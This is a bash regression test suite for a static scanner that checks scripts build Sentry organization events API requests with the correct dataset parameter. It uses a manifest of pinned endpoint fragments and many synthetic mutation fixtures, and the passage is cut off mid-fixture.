#!/usr/bin/env bash
# Static endpoint-bound pins for the Sentry organization /events/ dataset migration (#14247).
#
# A file-wide grep for `dataset=` cannot prove the token belongs to the organization events
# constructor: these scripts also carry project-scoped /events/ readers, comments, and sibling
# curl invocations. Each manifest row below therefore pins an exact endpoint+query fragment (or
# the endpoint-paired curl -G builder shape) in one file from the post-rebase census. The suite
# is a migration regression corpus, not a future-caller lint.
#
# The scanner is constructor-bound rather than raw-text-bound: shell comments and here-doc
# bodies do not count, continuation folding follows backslash-immediately-before-newline,
# direct URL assignments must be consumed later by a command-position curl/helper path without
# an intervening reassignment, --data-urlencode builders must carry -G, and dataset cardinality
# counts wrong or conflicting values too. It remains a finite-corpus scanner, not a general
# shell parser or a future-caller lint.
#
# Owned property: each finite manifest row keeps the intended organization-events constructor
# shape and dataset cardinality in the compliant source. The scanner's host, dataflow, and curl
# rejection rows are best-effort regression coverage only; they do not prove credential-host
# confinement. Credential/host confinement is explicitly outside the owned property.
# Independent credentialed sibling commands, mutation of opaque accepted argv array elements,
# runtime command/function/builtin lookup, runtime guard behavior, unmodeled curl configuration
# semantics, and unmodeled host/dataflow rewrites may evade the scanner even when the migration
# dataset pin stays correct. Issue #14301 tracks the shared runtime constructor/validator
# needed for that security property.
#
# Deliberate concealment is also outside the migration prefilter: eval, aliases, indirect
# expansion, generated printf keys, generated or runtime-computed control flow used for
# concealment, behavior hidden inside external sourced files, and deliberately generated opaque
# text. Ordinary shell/curl forms the lexer does not explicitly model are outside the accepted
# subset rather than silently claimed as covered. This is a migration regression corpus, not a
# security boundary.
#
# Values are synthesized; this suite reads source text only and never uses the network or a
# credential.

set -uo pipefail

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd "$HERE/.." && pwd)"
SCANNER="$REPO_ROOT/scripts/lib/sentry-events-dataset-scan.py"

fails=0
passes=0
cases=0
pass() { printf '  PASS: %s\n' "$1"; passes=$((passes + 1)); }
fail() { printf '  FAIL: %s\n' "$1" >&2; fails=$((fails + 1)); }

# Instrument self-test (ADR-193): drive both verdict helpers once and refuse to continue unless
# both counters moved. The two calls are undone so they do not count as cases.
p0=$passes; f0=$fails
pass "instrument self-test (pass)" >/dev/null
fail "instrument self-test (fail, expected)" 2>/dev/null
if (( passes != p0 + 1 || fails != f0 + 1 )); then
  printf 'FATAL: verdict helpers did not move their counters (passes %d->%d, fails %d->%d)\n' "$p0" "$passes" "$f0" "$fails" >&2
  exit 1
fi
passes=$p0; fails=$f0

# Byte-for-byte copy of the canonical assertion in plugins/soleur/test/test-helpers.sh
# (fixture-dir-operand-assert.test.sh drift-checks every copy). Guards the scratch root
# before any write lands under it.
assert_fixture_dir() {
  case "${1-}" in
    "") printf 'FATAL: fixture dir is EMPTY; git -C "" would operate on %s\n' "$PWD" >&2; exit 2 ;;
    */../*|*/..) printf 'FATAL: fixture dir %s contains ..; refusing\n' "$1" >&2; exit 2 ;;
    /proc/*|/sys/*|/dev/*) printf 'FATAL: fixture dir %s is a synthetic-fs path; refusing\n' "$1" >&2; exit 2 ;;
    /|//|/.) printf 'FATAL: fixture dir resolves to the filesystem root; refusing\n' >&2; exit 2 ;;
    /*) : ;;
    *)  printf 'FATAL: fixture dir %s is RELATIVE; refusing\n' "$1" >&2; exit 2 ;;
  esac
}

WORK="$(mktemp -d -t sentry-event-pins.XXXXXXXX)" || { echo "FATAL: no scratch root" >&2; exit 1; }
assert_fixture_dir "$WORK"
readonly WORK
trap 'rm -rf -- "$WORK"' EXIT INT TERM

[[ -f "$SCANNER" ]] || { echo "FATAL: scanner not found at $SCANNER" >&2; exit 1; }

resolve_path() {
  case "$1" in
    /*) printf '%s\n' "$1" ;;
    *) printf '%s/%s\n' "$REPO_ROOT" "$1" ;;
  esac
}

scan_accepts() { python3 "$SCANNER" "$@" >/dev/null 2>&1; }
scan_rejects() {
  local out rc
  if out="$(python3 "$SCANNER" "$@" 2>&1)"; then
    return 1
  else
    rc=$?
  fi
  # A validation failure is rc 1 with scanner-owned diagnostic text. A traceback,
  # usage error, missing interpreter, or empty abnormal exit is a harness/scanner
  # fault, never proof that the mutation was intentionally rejected.
  (( rc == 1 )) || return 1
  [[ -n "$out" ]] || return 1
  [[ "$out" != *Traceback* ]] || return 1
}
scanner_crash_is_not_a_rejection() {
  ! scan_rejects direct "$WORK" '/organizations/example/events/?dataset=errors&query=x' 1
}

scan_rejects_matching() { # <required diagnostic substring> <scanner args...>
  local expected="$1" out rc
  shift
  if out="$(python3 "$SCANNER" "$@" 2>&1)"; then
    return 1
  else
    rc=$?
  fi
  (( rc == 1 )) || return 1
  [[ -n "$out" ]] || return 1
  [[ "$out" != *Traceback* ]] || return 1
  [[ "$out" == *"$expected"* ]]
}

eval_row() { # <manifest row>
  local row="$1" type rel needle want file
  IFS='|' read -r type rel needle want <<< "$row"
  file="$(resolve_path "$rel")"
  if [[ ! -f "$file" ]]; then
    printf '%s: file missing\n' "$rel"
    return 1
  fi
  case "$type" in
    fresh|direct|control|spans) python3 "$SCANNER" "$type" "$file" "$needle" "$want" ;;
    builder) python3 "$SCANNER" builder "$file" "$needle" ;;
    rotate|sentry) python3 "$SCANNER" "$type" "$file" ;;
    *) printf '%s: unknown manifest row type %s\n' "$rel" "$type"; return 1 ;;
  esac
}

em_rows=0
em_failures=0
eval_manifest() { # <manifest-file> — every row is evaluated; no first-hit short circuit
  local row label type0 rel0 _rest0 fails_before
  fails_before=$fails
  em_rows=0
  em_failures=0
  while IFS= read -r row; do
    [[ -n "$row" ]] || continue
    em_rows=$((em_rows + 1))
    cases=$((cases + 1))
    IFS='|' read -r type0 rel0 _rest0 <<< "$row"
    label="${type0}:${rel0}"
    if eval_row "$row" >"$WORK/row.out" 2>&1; then
      pass "manifest row: $label"
    else
      fail "manifest row: $label"
      sed 's/^/        | /' "$WORK/row.out" >&2
    fi
  done < "$1"
  em_failures=$((fails - fails_before))
}

manifest_rows() {
  cat <<'ROWS'
fresh|apps/web-platform/infra/scripts/fresh-host-boot-trail.sh|/organizations/${SENTRY_ORG}/events/?dataset=errors&query=project%3A${SENTRY_PROJECT}%20${enc}&statsPeriod=14d&per_page=100&sort=-timestamp&field=timestamp&field=stage&field=host_name&field=detail|1
sentry|scripts/sentry-issue.sh||
rotate|scripts/rotate-sentry-actions-ro-token.sh||
direct|scripts/followthroughs/ac10-workspace-reconcile-sentry-4246.sh|/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=24h&per_page=10&field=title&field=timestamp&sort=-timestamp|1
direct|scripts/followthroughs/ac8-founder-ambiguous-soak-5673.sh|/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&start=${START}&end=${END}&per_page=10&field=title&field=timestamp&field=level|1
direct|scripts/followthroughs/accounted-beacon-live-6462.sh|/organizations/${ORG}/events/?dataset=errors&query=${enc}&start=${START}&end=${END}&per_page=100&field=title&field=timestamp|1
builder|scripts/followthroughs/anthropic-admin-key-6297.sh|errors|
direct|scripts/followthroughs/claude-5-6-watch-14844.sh|/organizations/jikigai-eu/events/?dataset=errors&query=${query_enc}&start=${START_ISO}&end=${END_ISO}&per_page=100&field=${tag}&field=timestamp&sort=-timestamp|1
direct|scripts/followthroughs/cron-machinery-soak-9272.sh|/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=${WINDOW_DAYS}d&per_page=10&field=title&field=timestamp&sort=-timestamp|1
direct|scripts/followthroughs/discord-blog-webhook-fallback.sh|/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=30d&per_page=10&field=title&field=timestamp&sort=-timestamp|1
direct|scripts/followthroughs/egress-enforce-probe-11361.sh|/organizations/${SENTRY_ORG}/events/?dataset=errors&query=project%3A${SENTRY_PROJECT}%20stage%3Aegress_enforce_probe&statsPeriod=14d&per_page=50&field=timestamp&field=stage&field=host_name&sort=-timestamp|1
builder|scripts/followthroughs/git-data-rehearsal-evidence.sh|errors|
direct|scripts/followthroughs/kb-semantic-oom-soak-13311.sh|/organizations/jikigai-eu/events/?dataset=errors&query=${query_enc}&start=${START_ISO}&end=${END_ISO}&per_page=10&field=title&field=timestamp&sort=-timestamp|1
direct|scripts/followthroughs/left-out-files-15115.sh|/organizations/jikigai-eu/events/?dataset=errors&query=${query_enc}&start=${START_ISO}&end=${END_ISO}&per_page=100&field=${1}&field=count()|1
direct|scripts/followthroughs/phase3-ga-soak-5274.sh|/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&start=${START}&end=${END}&per_page=10&field=title&field=timestamp&field=level|1
direct|scripts/followthroughs/readonly-shell-token-12668.sh|/organizations/jikigai-eu/events/?dataset=errors&query=${query_enc}&statsPeriod=24h&per_page=100&field=tags%5Bfeature%5D&field=tags%5Bop%5D&field=tags%5Bstatus%5D&field=tags%5Breason%5D&field=tags%5Bcause%5D&field=tags%5Bcode%5D&field=count()|1
direct|scripts/followthroughs/reconcile-ff-only-sentry-4977.sh|/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=24h&per_page=10&field=title&field=timestamp&field=level&sort=-timestamp|1
direct|scripts/followthroughs/workspaces-luks-soak-6604.sh|/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=${SOAK_DAYS}d&per_page=10&field=title&field=timestamp&sort=-timestamp|1
direct|scripts/followthroughs/zot-soak-6122.sh|/organizations/${ORG}/events/?dataset=errors&query=${enc}&start=${START}&end=${END}&per_page=100&field=title&field=timestamp|1
spans|scripts/followthroughs/cwv-field-rum-9178.sh|/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&start=${START}&end=${END}&per_page=100&field=transaction&field=timestamp&field=transaction.op&field=measurements.lcp&field=measurements.fcp&field=measurements.cls&field=measurements.inp&field=measurements.ttfb&field=release&field=user.email&field=user.ip&field=user.id&sort=-timestamp|1
spans|scripts/followthroughs/dashboard-cold-tiers-8978.sh|/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&statsPeriod=24h&per_page=10&field=transaction&field=timestamp&field=span.duration&sort=-timestamp|1
control|scripts/followthroughs/dispatch-recovery-sweeper-11211.sh|/organizations/jikigai-eu/events/?query=feature%3Aspawn-agent|2
control|tests/scripts/lib/bastion-host-replace-gate.sh|/organizations/jikigai-eu/events/?query=${enc}${2}&dataset=errors&per_page=100&sort=-timestamp&field=timestamp&field=stage&field=host_name&field=host_id&field=detail|1
ROWS
}

check_true() { # <name> <test-command...>
  local name="$1"; shift
  cases=$((cases + 1))
  if "$@"; then
    pass "$name"
  else
    fail "$name"
  fi
}

# The wrapper, not only pass/fail, owns the verdict. Function-local counters
# isolate the instruments without hiding parent reads behind suppressions.
run_check_true_controls() {
  local passes=0 fails=0 cases=0
  check_true "instrument check_true must-pass" true
  if (( passes != 1 || fails != 0 || cases != 1 )); then
    printf 'FATAL: check_true must-pass counters (passes=%d fails=%d cases=%d, expected 1/0/1)\n' "$passes" "$fails" "$cases" >&2
    return 1
  fi
  check_true "instrument check_true must-fail" false
  if (( passes != 1 || fails != 1 || cases != 2 )); then
    printf 'FATAL: check_true must-fail counters (passes=%d fails=%d cases=%d, expected 1/1/2)\n' "$passes" "$fails" "$cases" >&2
    return 1
  fi
}
instrument_p0=$passes; instrument_f0=$fails; instrument_c0=$cases
run_check_true_controls || exit 1
if (( passes != instrument_p0 || fails != instrument_f0 || cases != instrument_c0 )); then
  printf 'FATAL: check_true instruments leaked parent counters (before=%d/%d/%d after=%d/%d/%d)\n' "$instrument_p0" "$instrument_f0" "$instrument_c0" "$passes" "$fails" "$cases" >&2
  exit 1
fi

# Compare the fixed manifest census with the affected-runner edge census. The three meta entries
# are intentional: the suite itself, the scanner implementation, and the declarations file.
parity_exact_files() { # <manifest-file> <test-affected-paths.sh>
  [[ -r "$1" && -r "$2" ]] || return 2
  local edge_dump="$WORK/parity-edges.$$.${RANDOM:-0}"
  # The declarations file's contract is source-without-side-effects. Read the array Bash
  # actually materializes as well as the static opener count: subscript writes, +=, unset,
  # and mapfile/rearray shapes are runtime assignments even when they never spell NAME=(.
  if ! bash -c 'source "$1" >/dev/null 2>&1; declare -p AFFECTED_SCRIPTS_SENTRY_EVENTS_DATASET_PINS_PATHS >/dev/null 2>&1 && printf "%s\n" "${AFFECTED_SCRIPTS_SENTRY_EVENTS_DATASET_PINS_PATHS[@]}"' _ "$2" > "$edge_dump" 2>/dev/null; then
    printf 'affected edge array did not materialize when sourced\n' >&2
    return 1
  fi
  python3 - "$1" "$2" "$edge_dump" <<'PY'
import re
import sys

manifest_path, edge_path, edge_dump_path = sys.argv[1:4]
meta = {
    "scripts/sentry-events-dataset-pins.test.sh",
    "scripts/lib/sentry-events-dataset-scan.py",
    "scripts/lib/test-affected-paths.sh",
}
manifest = []
for raw in open(manifest_path, encoding="utf-8"):
    row = raw.rstrip("\n")
    if not row:
        continue
    parts = row.split("|")
    if len(parts) >= 2:
        manifest.append(parts[1])

arrays = []
current = None
unterminated = False
assignments = 0
array_start_re = re.compile(
    r"^\s*(?:(?:declare|local|readonly|typeset|export)(?:\s+-[A-Za-z]+)*\s+)?"
    r"AFFECTED_SCRIPTS_SENTRY_EVENTS_DATASET_PINS_PATHS\s*=\s*\("
)
for raw in open(edge_path, encoding="utf-8"):
    line = raw.strip()
    # The edge file's array elements are plain double-quoted paths; none carries `#`, so
    # stripping trailing shell comments here is enough for the opener spellings this audit
    # must count. Full shell parsing stays out of scope for this parity checker too.
    code = line.split("#", 1)[0].rstrip()
    match = array_start_re.match(code)
    if match:
        assignments += 1
        if current is not None:
            unterminated = True
        current = []
        rest = code[match.end():]
        current.extend(re.findall(r'"([^"]+)"', rest))
        if re.search(r"\)\s*$", rest):
            arrays.append(current)
            current = None
        continue
    if current is not None and code == ")":
        arrays.append(current)
        current = None
        continue
    if current is not None:
        element = re.fullmatch(r'"([^"]+)"', code)
        if element:
            current.append(element.group(1))
if current is not None:
    unterminated = True

errors = []
if unterminated:
    errors.append("affected edge array assignment is unterminated or nested")
if assignments != 1 or len(arrays) != 1:
    errors.append("affected edge array is assigned %s time(s) and closed %s time(s), wanted exactly one" % (assignments, len(arrays)))
# The sourced runtime array is the semantic edge list. The regex walker above remains only
# to reject nested/unterminated/multiple full compound assignments; it is not the source of
# truth for membership because NAME[index]=, NAME+=, unset, and mapfile all mutate the array
# without spelling the one opener form again.
edges = [line.rstrip("\n") for line in open(edge_dump_path, encoding="utf-8") if line.rstrip("\n")]
if len(manifest) != len(set(manifest)):
    errors.append("manifest contains duplicate subject paths")
if len(edges) != len(set(edges)):
    errors.append("affected edge array contains duplicate paths")
extra_meta = sorted(set(edges) - set(manifest))
if extra_meta != sorted(meta):
    errors.append("affected edge meta entries are %r, wanted %r" % (extra_meta, sorted(meta)))
subjects = sorted(set(edges) - meta)
if sorted(manifest) != subjects:
    errors.append("manifest subjects and affected edge subjects differ")
if errors:
    print("; ".join(errors), file=sys.stderr)
    sys.exit(1)
PY
}
parity_mismatches() {
  local out rc
  if out="$(parity_exact_files "$@" 2>&1)"; then
    return 1
  else
    rc=$?
  fi
  (( rc == 1 )) || return 1
  [[ -n "$out" ]] || return 1
  [[ "$out" != *Traceback* ]] || return 1
}
parity_crash_is_not_a_rejection() {
  ! parity_mismatches "$WORK/no-such-manifest.rows" "$WORK/no-such-test-affected.sh"
}

echo "== sentry organization events dataset pins =="
manifest_rows > "$WORK/manifest.rows"
eval_manifest "$WORK/manifest.rows"

check_true "manifest contains exactly the 23 post-rebase census rows" test "$em_rows" -eq 23
check_true "manifest subjects and affected-runner edges are in exact parity" parity_exact_files "$WORK/manifest.rows" "$REPO_ROOT/scripts/lib/test-affected-paths.sh"
check_true "a scanner traceback or crash is never accepted as a mutation rejection" scanner_crash_is_not_a_rejection

# Ordering/self-test rows: a compliant first row must not let a later noncompliant row escape,
# and the reverse order must evaluate past the first failure too. The checker is driven in a
# subshell so these synthetic verdicts do not enter the real totals.
cat > "$WORK/compliant.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
cat > "$WORK/noncompliant.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
printf 'direct|%s|/organizations/example/events/?dataset=errors&query=x|1\n' "$WORK/compliant.sh" > "$WORK/syn-forward.rows"
printf 'direct|%s|/organizations/example/events/?dataset=errors&query=x|1\n' "$WORK/noncompliant.sh" >> "$WORK/syn-forward.rows"
printf 'direct|%s|/organizations/example/events/?dataset=errors&query=x|1\n' "$WORK/noncompliant.sh" > "$WORK/syn-reverse.rows"
printf 'direct|%s|/organizations/example/events/?dataset=errors&query=x|1\n' "$WORK/compliant.sh" >> "$WORK/syn-reverse.rows"
eval_summary() (
  eval_manifest "$1" >/dev/null 2>&1
  printf '%s %s' "$em_rows" "$em_failures"
)
forward_summary="$(eval_summary "$WORK/syn-forward.rows")"
check_true "compliant-first then noncompliant-second evaluates both rows and reddens" test "$forward_summary" = "2 1"
reverse_summary="$(eval_summary "$WORK/syn-reverse.rows")"
check_true "noncompliant-first then compliant-second evaluates both rows and reddens" test "$reverse_summary" = "2 1"
: > "$WORK/empty.rows"
empty_summary="$(eval_summary "$WORK/empty.rows")"
check_true "empty manifest yields zero rows so the row-count/anti-vacuity floors reject it" test "$empty_summary" = "0 0"

# Constructor-binding self-tests: comments, inert assignments, here-doc text, contradictory
# duplicates, non-continuation whitespace, and missing -G must not satisfy the wire contract.
cat > "$WORK/direct-comment-copy.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=spans&query=x" # /organizations/example/events/?dataset=errors&query=x
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a compliant trailing comment cannot satisfy a reverted executable constructor" scan_rejects direct "$WORK/direct-comment-copy.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-separator-comment-copy.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=spans&query=x"
curl --disable --noproxy '*' --config - "$URL";# URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
EOF
check_true "a compliant comment after a shell separator cannot satisfy the constructor pin" scan_rejects direct "$WORK/direct-separator-comment-copy.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-inert-copy.sh" <<'EOF'
INERT="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
URL="https://sentry.io/api/0/organizations/example/events/?dataset=spans&query=x"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "an orphaned compliant assignment cannot satisfy the executable constructor pin" scan_rejects direct "$WORK/direct-inert-copy.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-heredoc-copy.sh" <<'EOF'
cat <<'TXT'
curl "https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
TXT
URL="https://sentry.io/api/0/organizations/example/events/?dataset=spans&query=x"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a compliant here-doc copy cannot satisfy the executable constructor pin" scan_rejects direct "$WORK/direct-heredoc-copy.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-conflicting-duplicate.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x&dataset=discover"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects a conflicting duplicate dataset key" scan_rejects direct "$WORK/direct-conflicting-duplicate.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-echo-copy.sh" <<'EOF'
echo 'curl "https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"'
EOF
check_true "a compliant string inside echo cannot pose as a curl constructor" scan_rejects direct "$WORK/direct-echo-copy.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-producer-strip.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
URL="${URL/dataset=errors&/}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "reassigning the producer variable before curl reddens even when source text remains" scan_rejects direct "$WORK/direct-producer-strip.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-producer-printf-strip.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
printf -v URL '%s' "${URL/dataset=errors&/}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "printf -v reassignment of the producer variable before curl reddens" scan_rejects direct "$WORK/direct-producer-printf-strip.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-producer-array-strip.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
URL[0]="${URL/dataset=errors&/}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "array-element reassignment of the producer variable before curl reddens" scan_rejects direct "$WORK/direct-producer-array-strip.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-producer-read-strip.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
read -r URL <<<"${URL/dataset=errors&/}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "read reassignment of the producer variable before curl reddens" scan_rejects direct "$WORK/direct-producer-read-strip.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-producer-unset.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
unset URL
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "unsetting the producer variable before curl reddens" scan_rejects direct "$WORK/direct-producer-unset.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-consumer-before-assignment.sh" <<'EOF'
curl --disable --noproxy '*' --config - "$URL"
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
EOF
check_true "a consumer before the assignment cannot bind the producer backwards in time" scan_rejects direct "$WORK/direct-consumer-before-assignment.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-header-reference.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - -H "X-Endpoint:$URL"
EOF
check_true "a producer reference inside a header value cannot pose as the curl URL operand" scan_rejects direct "$WORK/direct-header-reference.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-duplicate-errors.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x&dataset=errors"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects a repeated dataset=errors key" scan_rejects direct "$WORK/direct-duplicate-errors.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-duplicate-spans.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x&dataset=spans"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a direct constructor rejects a conflicting dataset=spans key" scan_rejects direct "$WORK/direct-duplicate-spans.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-consumer-url-query.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - --url-query 'dataset=spans' "$URL"
EOF
check_true "a direct consumer rejects an added --url-query dataset selector" scan_rejects direct "$WORK/direct-consumer-url-query.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-consumer-short-data.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl -G --config - -d 'dataset=spans' "$URL"
EOF
check_true "a direct consumer rejects short -d as a second dataset producer" scan_rejects direct "$WORK/direct-consumer-short-data.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-consumer-concatenated-url.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL&dataset=spans"
EOF
check_true "a direct consumer rejects concatenating a second dataset onto the URL operand" scan_rejects direct "$WORK/direct-consumer-concatenated-url.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-producer-prefixed-read-strip.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
IFS= read -r URL <<<"${URL/dataset=errors&/}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "an environment-prefixed read reassignment of the producer reddens" scan_rejects direct "$WORK/direct-producer-prefixed-read-strip.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-producer-command-printf-strip.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
command printf -v URL '%s' "${URL/dataset=errors&/}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a command-prefixed printf -v reassignment of the producer reddens" scan_rejects direct "$WORK/direct-producer-command-printf-strip.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-producer-prefixed-unset.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
IFS= unset URL
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "an environment-prefixed unset of the producer reddens" scan_rejects direct "$WORK/direct-producer-prefixed-unset.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-shortcircuit-and.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
false && curl --disable --noproxy '*' --config - "$URL"
URL="${URL/dataset=errors&/}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a short-circuited && consumer cannot bind the producer before a stripped live request" scan_rejects direct "$WORK/direct-shortcircuit-and.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-shortcircuit-or.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
true || curl --disable --noproxy '*' --config - "$URL"
URL="${URL/dataset=errors&/}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a short-circuited || consumer cannot bind the producer before a stripped live request" scan_rejects direct "$WORK/direct-shortcircuit-or.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-midline-producer-strip.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
:; URL="${URL/dataset=errors&/}"
curl --disable --noproxy '*' --config - "$URL"
EOF
check_true "a producer rewrite after a midline shell separator reddens" scan_rejects direct "$WORK/direct-midline-producer-strip.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cp "$REPO_ROOT/scripts/followthroughs/ac10-workspace-reconcile-sentry-4246.sh" "$WORK/direct-tail-dropped.sh"
python3 - "$WORK/direct-tail-dropped.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace("&sort=-timestamp", "", 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # the needle is literal shell source text; its expansions must not expand here
check_true "a direct constructor cannot drop its pinned ordering tail outside the dataset fragment" scan_rejects direct "$WORK/direct-tail-dropped.sh" '/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=24h&per_page=10&field=title&field=timestamp&sort=-timestamp' 1

cat > "$WORK/direct-quoted-heredoc-hide.sh" <<'FIXTURE'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
echo "literal <<EOF in a string"
URL="${URL/dataset=errors&/}"
EOF
curl --disable --noproxy '*' --config - "$URL"
FIXTURE
check_true "a quoted heredoc marker cannot hide a producer rewrite" scan_rejects direct "$WORK/direct-quoted-heredoc-hide.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-unrecognized-heredoc.sh" <<'EOF'
cat <<'END-DATA'
curl "https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
END-DATA
EOF
check_true "an unrecognized heredoc delimiter fails closed instead of scanning its body" scan_rejects direct "$WORK/direct-unrecognized-heredoc.sh" '/organizations/example/events/?dataset=errors&query=x' 1

mkdir -p "$WORK/cwv-query-rebound"
cp "$REPO_ROOT/scripts/followthroughs/cwv-field-rum-9178.sh" "$WORK/cwv-query-rebound/cwv-field-rum-9178.sh"
python3 - "$WORK/cwv-query-rebound/cwv-field-rum-9178.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'QUERY="${ROUTE_FILTER}${RELEASE_FILTER:+ ${RELEASE_FILTER}} is_transaction:true ${OP_CLAUSE}"\n'
s = s.replace(needle, needle + "QUERY='transaction:/other'\n", 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # the needle is literal shell source text; its expansions must not expand here
check_true "spans rejects rebinding QUERY before the shared QUERY_ENC derivation" scan_rejects spans "$WORK/cwv-query-rebound/cwv-field-rum-9178.sh" '/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&start=${START}&end=${END}' 1

mkdir -p "$WORK/cwv-query-printf-rebound"
cp "$REPO_ROOT/scripts/followthroughs/cwv-field-rum-9178.sh" "$WORK/cwv-query-printf-rebound/cwv-field-rum-9178.sh"
python3 - "$WORK/cwv-query-printf-rebound/cwv-field-rum-9178.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'QUERY="${ROUTE_FILTER}${RELEASE_FILTER:+ ${RELEASE_FILTER}} is_transaction:true ${OP_CLAUSE}"\n'
